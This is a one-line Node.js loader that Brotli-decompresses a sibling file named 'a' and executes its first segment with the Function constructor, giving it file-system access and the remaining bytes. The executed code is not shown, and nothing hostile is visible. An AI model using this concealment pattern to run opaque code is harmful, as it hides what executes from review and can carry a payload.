import*as f from'node:fs';import{brotliDecompressSync as b}from'node:zlib';let d=b(f.readFileSync(import.meta.dirname+'/a')),z=d.indexOf(0);Function('f','W',d.subarray(0,z)+'')(f,d.subarray(z+1))
